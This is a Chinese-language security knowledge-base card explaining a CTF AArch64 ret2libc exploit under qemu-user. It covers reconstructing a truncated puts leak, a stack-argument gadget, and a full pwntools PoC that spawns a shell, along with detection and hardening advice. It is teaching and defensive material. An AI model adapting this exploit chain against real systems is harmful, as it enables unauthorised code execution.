---
id: binary-pwn-rop-aarch64-qemu-libc-leak-truncation-ldr-x0-stack-arg
title: AArch64(qemu-user) ret2libc：puts 泄 libc 被地址中间 0x00 截断，按 qemu 固定高段补全基址，再用 ldr x0,[sp,#0x18] 栈取参 gadget 调 system
type: scenario
domain: binary
path: binary/pwn/rop
technique: aarch64-qemu-libc-leak-truncation-fixed-high-base-stack-arg-gadget
tags:
- pwn
- aarch64
- arm64
- rop
- ret2libc
- qemu
- libc-leak
- gadget
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1039
  verified_at: '2026-12-10T10:39:02+08:00'
  notes: 已对照原文与图 19/21/22 核对：菜单 1 走 leak(read 指针后 puts)、菜单 2 overflow() gets(s[128]) 偏移 0x88；泄露收到 3 字节后按 qemu 高段补全（正文 0x5500000000、exp 0x4000000000 不一致已在卡内注明需按环境核对）；gadget 偏移 0x63e5c 的 ldr x0,[sp,#0x18];ldp x29,x30,[sp],#0x20;ret 槽位契约推导正确，原文 exp 槽位与 ldp 语义不一致之处卡内已显式说明并给出校正骨架；未实际复现
url: /docs/binary/pwn/rop/binary-pwn-rop-aarch64-qemu-libc-leak-truncation-ldr-x0-stack-arg/
draft: false
kb_aliases:
- aarch64 ret2libc
- qemu-aarch64 libc 截断
- '0x5500000000'
- '0x4000000000'
- 'ldr x0, [sp, #0x18]'
- 'ldp x29, x30, [sp], #0x20'
---

## 一句话结论

qemu-user 跑 AArch64 程序时，libc 被加载在固定的高地址段（如 `0x5500000000` 或 `0x4000000000` 量级），泄露出的 libc 指针第 4 字节恰为 `0x00`，`puts` 类字符串泄露会在此截断（通常只能读回 3 字节）；利用时用「泄露的低 3 字节 − 符号偏移 + qemu 已知高段基址」重建 libc 基址，再用 libc 里的 `ldr x0, [sp, #0x18]; ldp x29, x30, [sp], #0x20; ret` gadget 从栈上取参调用 `system("/bin/sh")`。

## 原理

- **泄露接口**：本例 `leak()` 读入 8 字节到指针变量后 `puts(buf)`——即攻击者传一个地址，程序把该地址处的字节当 C 字符串输出。传 `puts@got` 即可打印 GOT 中 `puts` 的真实地址。
- **为什么截断**：qemu-user 把客户机共享库映射在固定高段，地址形如 `0x00000055_00XX_XXXX`（或 `0x00000040_00XX_XXXX`）。小端序下指针字节序列为 `XX XX XX 00 55 00 00 00`——第 4 字节是 `0x00`，`puts` 输出到这里就结束，所以只能拿到低 3 字节（本例 `u64(p.recv(3).ljust(8,b'\x00'))`）。
- **为什么能补全**：qemu-user 默认无 ASLR 式随机映射，库加载高段在一次运行/一个部署内固定，且低 3 字节足以容纳 `puts` 偏移加加载偏置（`(libc_base - 高段基址) + puts 偏移 < 0x1000000`）。于是 `libc_base = 泄露低3字节 - libc.sym['puts'] + 高段基址`；高段基址按环境确定（原文正文写 `0x5500000000`，其 exp 实际使用 `0x4000000000` 并把前者注释掉——不同 qemu 版本/部署会变，必须在本地 gdb 或已知环境核对，不能照抄单一常量）。
- **栈取参 gadget**：`ldr x0, [sp, #0x18]; ldp x29, x30, [sp], #0x20; ret` 在进入时以 `sp` 为基准：`x0 = [sp+0x18]`（参数）、`x29/x30 = [sp]/[sp+8]`（`x30` 即下一条返回地址）、随后 `sp += 0x20` 并 `ret` 到 `x30`。因此链上槽位契约为：`[sp]=x29 占位`、`[sp+8]=system`、`[sp+0x10]=占位`、`[sp+0x18]="/bin/sh" 指针`，`ret` 进入 `system` 时 `x0` 已指向 `/bin/sh`。
- **为什么用这个 gadget**：AArch64 没有 x86 式 `pop rdi; ret`；本例二进制/少 gadget 场景下没有 `pop x0`，借 libc 内 `ldr x0,[sp,#n]` 型序列即可「从栈上取参 + 返回」，且自带 `ldp` 续跳，一次 gadget 完成供参与调用两件事。

## 触发条件

- AArch64（`aarch64-64-little`）动态链接 ELF，在 qemu-user（`qemu-aarch64 -L <sysroot>`）下运行；无 PIE 或已知代码基址、无 canary，存在 `gets`/`read` 类栈溢出（本例 `char s[128]` + `gets`，偏移 0x88 到保存 `x30`）。
- 程序提供「读入指针再 `puts(指针)`」之类的任意地址字符串泄露原语（或等价 GOT 泄露），且能对同一进程二次触发溢出。
- 已知目标 libc（符号偏移），并知道该环境下 qemu 加载库的高段基址（或能用其他泄露补全高字节）。
- libc 中存在 `ldr x0, [sp, #0x18]` 类取参 gadget（偏移按目标 libc 搜索）。

## 利用步骤

1. 菜单选泄露功能，向「读指针再 puts」的接口发送 `p64(puts@got)`，接收并被截断的 3 字节泄露。
2. `libc_base = u64(leak3.ljust(8, b'\x00')) - libc.sym['puts'] + 高段基址`；用 gdb（`qemu-aarch64 -g 端口` + `gdb-multiarch`）核对算出的 `system`/`/bin/sh` 地址是否落在 libc 映射区间。
3. 在 libc 中搜 `ldr x0, [sp, #0x18]` 型 gadget（本例偏移 0x63e5c），记录其 `[sp+8]=x30`、`[sp+0x18]=x0` 的槽位契约。
4. 二次溢出 payload：`填充(0x88) + gadget + 占位 + system + 占位 + binsh`，使 `x30` 槽指向 `system`、`x0` 槽指向 `/bin/sh`。
5. 交互 getshell；若 `system` 返回后需要继续链，把 `system` 返回地址槽也按 gadget 的 `sp+0x20` 步进布置。

## PoC

按原文 gadget 语义校正后的核心骨架（地址与常量按环境重算；原文 exp 打印的填充量与槽位契约不一致，已按 `ldp` 语义调整）：

```python
from pwn import *
context(os='linux', arch='aarch64', log_level='debug')
elf  = ELF('./pwn')
libc = ELF('./libc.so.6')
p = process(["qemu-aarch64", "-L", "/usr/aarch64-linux-gnu/", "./pwn"])

# 1) 菜单 1：leak(puts@got) —— 接口读入 8 字节指针后 puts(该地址)
p.recvuntil(b'>'); p.send(b'1')
p.recvuntil(b'sensible>>'); p.send(p64(elf.got['puts']))
leak3 = u64(p.recv(3).ljust(8, b'\x00'))
libc_base = leak3 - libc.sym['puts'] + 0x5500000000   # 高段基址按环境核对（原文 exp 用 0x4000000000）

# 2) 菜单 2：gets 溢出，gadget 从栈取参
gadget = libc_base + 0x63e5c    # ldr x0,[sp,#0x18]; ldp x29,x30,[sp],#0x20; ret
system = libc_base + libc.sym['system']
binsh  = libc_base + next(libc.search(b'/bin/sh\x00'))

payload  = b'a' * 0x88
payload += p64(gadget)
payload += p64(0)               # [sp]    -> x29
payload += p64(system)          # [sp+8]  -> x30，gadget 返回即进入 system
payload += p64(0)               # [sp+0x10] 占位
payload += p64(binsh)           # [sp+0x18] -> x0
p.recvuntil(b'>'); p.send(b'2')
p.recvuntil(b'>')
p.sendline(payload)
p.interactive()
```

说明：原文 exp 写的是 `gadget + b'a'*0x18 + p64(system) + p64(0) + p64(binsh)`，按其反汇编帧（`gets` 缓冲区 128 字节、偏移 0x88 到保存 `x30`）推演，`x30` 槽会落在填充里导致返回崩溃；照抄前务必用 gdb 校准槽位，核心契约是「gadget 入口 `sp+8` 放 system、`sp+0x18` 放 `/bin/sh`」。

## 变体与关联

- 变体：有 `__libc_csu_init` LDP/BLR 段时可用 ret2csu 设参，见 [[binary-pwn-rop-aarch64-ret2csu-register-mapping-ret2libc]]、[[binary-pwn-rop-aarch64-ret2csu-mprotect-shellcode]]。
- 变体：PAC 场景下签名 oracle 也把 `ldr x0,[sp,#0x18]; ret` 当作取参 gadget，见 [[binary-pwn-arm64-pac-function-pointer-signing-oracle]]（无 PAC 的普通 ret2libc 与之机制不同）。
- 关联：AArch64 基础 ret2win/栈溢出与 qemu 调试见 [[binary-pwn-stack-arm32-ret2win-backdoor-qemu]]（寄存器命名对照）与 [[code-analysis-dynamic-debugging-heterogeneous-arch-qemu-gdb-multiarch]]。
- 关联：x86 上 GOT 泄露按 NUL 截断补全的思路可对照 [[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]（按泄露低字节匹配 libc 版本）。

## 检测与防御

- 加固：开启 PIE/ASLR（qemu 下也应开启随机化或部署在真实内核），使高段基址不可预测；开启栈 canary 与 Full RELRO。
- 加固：避免向不可信输入提供「任意指针 + puts」型接口；菜单式程序的泄露功能应限制可读范围。
- 检测（分析侧）：二进制出现 `read(&ptr, 8); puts(ptr)` 型任意读代码就是高危泄露原语；libc 中出现 `ldr x0, [sp, #n]` 型取参 gadget 时重点关注调用现场。
- 检测（运行时）：进程从 GOT 读出自身库函数地址并作为字符串输出，随后栈上出现「libc gadget + system + 字符串地址」布局，属典型异常控制流。
